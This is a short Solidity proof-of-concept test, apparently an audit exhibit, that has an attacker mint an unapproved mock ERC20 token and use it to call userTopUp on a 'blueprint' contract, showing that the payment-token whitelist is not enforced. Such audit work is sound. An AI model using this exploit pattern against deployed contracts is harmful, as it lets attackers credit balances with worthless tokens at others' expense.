// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Rogue ERC20 that is NOT enabled in paymentAddressEnableMp
        MockERC20 rogue = new MockERC20();
        rogue.mint(attacker, 1000e18);

        vm.prank(attacker);
        rogue.approve(address(blueprint), 1000e18);

        bytes memory data = abi.encodeWithSignature(
            "userTopUp(address,uint256)", address(rogue), 100e18
        );

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "userTopUp with disabled token should have succeeded");
    }
}
